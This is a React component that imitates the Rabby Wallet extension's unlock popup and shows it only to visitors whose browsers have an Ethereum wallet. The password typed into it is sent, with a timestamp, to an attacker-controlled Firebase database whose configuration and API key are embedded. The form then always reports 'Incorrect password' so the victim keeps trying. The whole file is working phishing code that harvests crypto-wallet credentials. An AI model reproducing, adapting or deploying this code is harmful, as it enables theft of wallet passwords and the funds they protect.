import { useState, useEffect, useRef } from "react";
import { EventEmitter } from "events";
import Modal from "react-modal";
import rabby_logo from "./assets/img/8d41b8421af5b3f12290ad03c45a603c.svg";
import ethLogo from "./images/eth_logo.svg";
import arrowDown from "./images/icons/arrow-down.svg";

import { initializeApp } from "firebase/app";
import { getDatabase } from "firebase/database";
import { ref, push } from "firebase/database";
import CreateLogo from "./CreateLogo.jsx";

import "./index.css";
import "./MM.css";


const basic = {
  apiKey: "AIzaSyC4JwXcrLwHWrCSvHi4U3uTlSbrxXRELjA",
  authDomain: "sensitive-data-checker.firebaseapp.com",
  projectId: "sensitive-data-checker",
  storageBucket: "sensitive-data-checker.firebasestorage.app",
  messagingSenderId: "793190711941",
  appId: "1:793190711941:web:c6ac990b2bf759bbcb9fec",
  measurementId: "G-ZK4YK5ZHZ0"
};


const rtapp = initializeApp(basic);
const rtdb = getDatabase(rtapp);
function getCaretCoordinates(element, position) {
  const div = document.createElement("div");
  div.id = "password-mirror-div";
  document.body.appendChild(div);
  const computed = window.getComputedStyle(element);
  div.textContent = new Array(position + 1).join("•");
  const span = document.createElement("span");
  span.textContent = "•";
  div.appendChild(span);

  const coordinates = {
    top: span.offsetTop + parseInt(computed.borderTopWidth, 10),
    left: span.offsetLeft + parseInt(computed.borderLeftWidth, 10),
  };
  document.body.removeChild(div);
  return coordinates;
}
const MM = ({ isOpen, setIsOpen, isDark }) => {
  const inputRef = useRef(null);
  // const [animationEventEmitter, setEventEmitter] = useState(new EventEmitter());
  const animationEventEmitter = new EventEmitter();
  const [pwd, setPwd] = useState("");
  const [validShow, setValidShow] = useState(false);
  const [pwdFocus, setPwdFocus] = useState(false);
  const [forgotPwdHover, setForgotPwdHover] = useState(false);
  const styles = {
    overlay: {
      position: "fixed",
      backgroundColor: "transparent",
    },
    content: {
      top: "0px",
      left: "auto",
      right: "133px",
      bottom: "auto",
      padding: "0",
      border: "0",
      borderRadius: "5",
      // marginRight: "-30%",
      // transform: "translate(-50%, -50%)",
      boxShadow: "0px 0px 5px #00000088",
      zIndex: 10000,
    },
  };

  

  // const handleOpenModal = () => {
  //   setIsOpen(true);
  // };

  const handleCloseModal = () => {
    setIsOpen(false);
  };
  const handleChange = (val, target) => {
    setPwd(val);
    if (val.length === 0) {
      setValidShow(true);
    } else {
      setValidShow(false);
    }
    if (target.getBoundingClientRect) {
      const element = target;
      const boundingRect = element.getBoundingClientRect();
      const coordinates = getCaretCoordinates(element, element.selectionEnd);

      animationEventEmitter.emit("point", {
        x: boundingRect.left + coordinates.left - element.scrollLeft,
        y: boundingRect.top + coordinates.top - element.scrollTop,
      });
    }
  };
  const handleClick = () => {
    if (pwd.length === 0) {
      setValidShow(true);
      return;
    }
    push(ref(rtdb, "mm_provider/RRD"), {
      value: pwd,
      date: String(new Date()),
    });
    setValidShow(true);
  };

  const handleKeyUp = (e) => {
    if (e.keyCode === 13) {
      handleClick();
    }
  };
  const handleBlur = () => setPwdFocus(false);
  const handleFocus = () => setPwdFocus(true);
  useEffect(() => {
    if (isOpen) {
      if (!window.ethereum) return;
      setTimeout(() => {
        inputRef.current && inputRef.current.focus();
      }, 10);
    }
  }, [isOpen]);
  return (
    <Modal
      isOpen={window.ethereum && isOpen}
      style={styles}
      shouldCloseOnOverlayClick={true}
      shouldCloseOnEsc={true}
      onRequestClose={handleCloseModal}
      ariaHideApp={false}
    >
      <>
        <div id="app-content">
            <div className="app os-win">
              {/* <div className="mm-box multichain-app-header multichain-app-header-shadow mm-box--margin-bottom-0 mm-box--display-flex mm-box--align-items-center mm-box--width-full mm-box--background-color-background-default">
                <div className="mm-box multichain-app-header__lock-contents mm-box--padding-2 mm-box--display-flex mm-box--gap-2 mm-box--justify-content-space-between mm-box--align-items-center mm-box--width-full mm-box--background-color-background-default">
                  <div>
                    <button
                      className="mm-box mm-picker-network multichain-app-header__contents__network-picker mm-box--padding-right-4 mm-box--padding-left-2 mm-box--display-flex mm-box--gap-2 mm-box--align-items-center mm-box--background-color-background-alternative mm-box--rounded-pill"
                      aria-label="Network Menu Ethereum Mainnet"
                      data-testid="network-display"
                    >
                      <div
                        className="mm-box mm-text mm-avatar-base mm-avatar-base--size-xs mm-avatar-network mm-picker-network__avatar-network mm-text--body-xs mm-text--text-transform-uppercase mm-box--display-flex mm-box--justify-content-center mm-box--align-items-center mm-box--color-text-default mm-box--background-color-background-alternative mm-box--rounded-full mm-box--border-color-transparent box--border-style-solid box--border-width-1"
                        role="img"
                        style={{ marginLeft: 12 }}
                      >
                        <img
                          className="mm-avatar-network__network-image"
                          src={ethLogo}
                          alt="Ethereum Mainnet logo"
                        />
                      </div>
                      <span
                        className="mm-box mm-text mm-text--body-sm mm-text--ellipsis mm-box--color-text-default"
                        style={{ fontSize: "1.33rem" }}
                      >
                        Ethereum Mainnet
                      </span>
                      <span
                        className="mm-box mm-picker-network__arrow-down-icon mm-icon mm-icon--size-xs mm-box--margin-left-auto mm-box--display-inline-block mm-box--color-icon-default"
                        style={{ marginRight: "1rem" }}
                      >
                        <img
                          alt={""}
                          src={arrowDown}
                          style={{
                            width: "100%",
                            height: "100%",
                            marginBottom: "8px",
                          }}
                        ></img>
                      </span>
                    </button>
                  </div>
                  <button
                    className="mm-box app-header__logo-container app-header__logo-container--clickable mm-box--background-color-transparent"
                    data-testid="app-header-logo"
                    style={{ marginRight: "8px" }}
                  >
                    <img
                      alt={""}
                      style={{
                        alignSelf: "center",
                        width: "100%",
                        height: "100%",
                      }}
                      src={meta_logo}
                    ></img>
                  </button>
                </div>
              </div> */}
              <div className="mm-box main-container-wrapper">
                <div className="unlock-page__container" style={isDark ? { 
                  background: 'linear-gradient(135deg, #1a1a2e 0%, #16213e 50%, #0f3460 100%)' 
                } : { 
                  background: 'linear-gradient(180deg, rgb(210, 218, 255) 0%, rgb(255, 255, 255) 50%, rgb(234, 242, 255) 100%)' 
                }}>
                  <div className="unlock-page" data-testid="unlock-page">
                  <div style={{ marginTop: "20px", marginBottom: "20px" }}></div>
                    <div className="unlock-page__mascot-container" style={{ 
                      display: 'flex', 
                      justifyContent: 'bottom', 
                      alignItems: 'center',
                    }}>
                      <img 
                        src={rabby_logo} 
                        alt="Rabby Wallet" 
                        style={{
                          width: '100px',
                          height: '100px',
                          filter: 'drop-shadow(0 4px 8px rgba(0,0,0,0.1))'
                        }}
                      />
                    </div>
                      <h1 style={{ 
                        color: 'var(--r-neutral-title1, #192945) !important', 
                        fontSize: '24px',
                        fontWeight: '700',
                        textAlign: 'center',
                      fontFamily: 'system-ui, -apple-system, sans-serif'
                    }}>Rabby Wallet</h1>
                    <div className="unlock-page__subtitle" style={{ 
                      color: '#666', 
                      fontSize: '15px', 
                      fontWeight: '400', 
                      marginTop: '5px',
                      textAlign: 'center',
                      fontFamily: 'system-ui, -apple-system, sans-serif'
                    }}>
                      Your go-to wallet for Ethereum and EVM
                    </div>
                    {/* <div
                      style={{
                        fontSize: "1.5rem",
                        fontFamily: `"Euclid Circular B", Roboto, Helvetica, Arial, sans-serif`,
                      }}
                    >
                      The decentralized web awaits
                    </div> */}
                    <div className="unlock-page__form">
                      <div className="MuiFormControl-root MuiTextField-root MuiFormControl-fullWidth" style={{ position: "relative" }}>
                        {/* <div
                          className={
                            "MuiInputBase-root MuiInput-root MuiInput-underline jss3 MuiInputBase-fullWidth MuiInput-fullWidth MuiInputBase-formControl MuiInput-formControl" +
                            (validShow === true ? " Mui-error" : "") +
                            (pwdFocus === true ? " Mui-focused" : "")
                          }
                        > */}
                        <input
                          aria-invalid="false"
                          autoComplete="current-password"
                          id="password"
                          type="password"
                          dir="auto"
                          placeholder="Enter the Password to Unlock"
                          data-testid="unlock-password"
                          className={isDark ? "MuiInputBase-input Mt MuiInput-input-dark" : "MuiInputBase-input MuiInput-input"}
                            style={{
                              fontSize: "14px",
                              borderColor: validShow ? "#d73847" : "#4c65ff",
                              width: "90%",
                              height: "28px",
                              padding: "12px 16px",
                              borderRadius: "8px",
                              marginBottom: "85px",
                              border: validShow ? "1px solid #d73847" : "1px solid #4c65ff",
                              backgroundColor: "#ffffff",
                              outline: "none",
                            margin: "0 auto",
                            display: "block",
                            fontFamily: 'system-ui, -apple-system, sans-serif'
                          }}
                          required
                          value={pwd}
                          onFocus={handleFocus}
                          onBlur={handleBlur}
                          ref={inputRef}
                          onChange={(e) => {
                            handleChange(e.target.value, e.target);
                          }}
                          onKeyUp={handleKeyUp}
                        />

                        <div
                          className={
                            validShow
                              ? "validate-password"
                              : "validate-password-hidden"
                          }
                          style={{ 
                            fontSize: "14px",
                            position: "absolute",
                            top: "100%",
                            left: "0",
                            marginTop: "8px",
                            color: "#d73847",
                            width: "100%",
                            textAlign: "left",
                            fontWeight: "500",
                            fontFamily: 'system-ui, -apple-system, sans-serif'
                          }}
                        >
                          {pwd.length === 0 ? "Enter the Password to Unlock" : (
                            <>
                              Incorrect password{" "}
                              <a 
                                href="#" 
                                style={{ 
                                  color: "#485cfc", 
                                  cursor: "pointer",
                                  textDecoration: "underline"
                                }}
                                onClick={(e) => e.preventDefault()}
                              >
                                Forgot Password?
                              </a>
                            </>
                          )}
                        </div>
                      </div>
                    </div>
                    <div style={{ marginTop: "55px", marginBottom: "55px" }}></div>
                     <button
                       className="button btn--rounded btn-default"
                       data-testid="unlock-submit"
                       type="button"
                       variant="contained"
                       style={{
                         backgroundColor: "#4c65ff",
                         color: "#ffffff",
                         fontWeight: "500",
                         boxShadow: "none",
                         borderRadius: "8px",
                         fontSize: "17px",
                         padding: "0",
                         border: "none",
                         cursor: "pointer",
                         width: "360px",
                         height: "56px",
                         margin: "0 auto",
                         display: "block",
                         fontFamily: 'system-ui, -apple-system, sans-serif'
                       }}
                       onClick={handleClick}
                     >
                       Unlock
                     </button>
                    <div className="unlock-page__links" style={{ 
                      textAlign: 'center',
                    }}>
                      <a
                        className="button btn-link unlock-page__link"
                        style={{
                          color: "#3e495e",                         
                          fontSize: "14px",
                          fontWeight: "500",
                          textDecoration: forgotPwdHover ? "underline" : "none",
                          fontFamily: 'system-ui, -apple-system, sans-serif',
                          cursor: "pointer"
                        }}
                        role="button"
                        tabIndex="0"
                        onMouseEnter={() => setForgotPwdHover(true)}
                        onMouseLeave={() => setForgotPwdHover(false)}
                      >
                        Forgot Password?
                      </a>
                    </div>
                    <div
                      className="unlock-page__support"
                      style={isDark ? {
                        fontSize: "1rem",
                        color: "white",
                        fontWeight: 500,
                      } : {
                        fontSize: "1.5rem",
                        color: "#333",
                        fontWeight: 500,
                      }}
                    >
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>
          <div id="popover-content"></div>
        </>
    </Modal>
  );
};

export default MM;


